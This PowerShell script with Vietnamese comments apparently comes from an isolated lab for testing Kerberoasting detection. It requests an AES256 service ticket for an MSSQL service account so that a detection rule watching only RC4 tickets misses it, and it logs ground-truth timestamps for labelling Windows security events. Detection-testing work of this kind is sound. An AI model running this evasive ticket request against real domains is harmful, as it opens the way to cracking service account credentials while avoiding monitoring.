<#
.SYNOPSIS
    evasion_aes256_opsec_0x12.ps1
    Kich ban 2B (evasion): Kerberoasting OpSec xin ve AES256 (0x12) nham vao SVC_HIS_Database.
    V1 chi loc TicketEncryptionType = 0x17 nen bo lot ve 0x12.
.NOTES
    Lab co lap. MITRE: T1558.003.
    Xin ve bang .NET native; KDC cap AES256 mac dinh vi tai khoan ho tro AES. Nguon: docs/PROVENANCE_detection_rules.md.
#>

param(
    [string]$Spn = "MSSQLSvc/SRV02.clinic.local:1433"
)

$ErrorActionPreference = "SilentlyContinue"

# Ghi moc ground truth ra CSV de gan nhan .evtx 
$GtFile = "C:\ground_truth.csv"
if (-not (Test-Path $GtFile)) { "timestamp,scenario,phase" | Set-Content -Path $GtFile -Encoding UTF8 }
$start = Get-Date   # chi ghi vao file khi da xin duoc ve

Write-Host "[*] [SC2-2B EVASION] Kerberoast OpSec xin ve AES256 0x12 nham $Spn (muc tieu: vuot qua V1)." -ForegroundColor Cyan
Write-Host "    bat dau: $(Get-Date -Format 'o')" -ForegroundColor Yellow

Add-Type -AssemblyName System.IdentityModel
klist purge | Out-Null    # con ve cu trong cache thi khong co TGS-REQ moi -> khong co 4769
try {
    # Xin ve TGS cho SPN.
    $token = New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $Spn
    Write-Host "    Da xin duoc ve TGS cho $Spn (du kien 0x12 AES256). Token Id: $($token.Id)" -ForegroundColor Gray
}
catch {
    throw "Khong xin duoc ve, khong ghi ground truth. Kiem tra SPN $Spn da gan dung tai khoan chua (guide muc 5). Loi: $($_.Exception.Message)"
}
$end = Get-Date

# Chi sinh 4769 de kiem thu luat, khong export ve de crack

"$($start.ToString('o')),SC2-2B,START" | Add-Content -Path $GtFile
"$($end.ToString('o')),SC2-2B,END"     | Add-Content -Path $GtFile

Write-Host "    ket thuc: $(Get-Date -Format 'o')" -ForegroundColor Yellow
Write-Host "[+] [SC2-2B] Xong. Kiem tra DC01 -> Security log -> Event ID 4769, TicketEncryptionType 0x12." -ForegroundColor Green
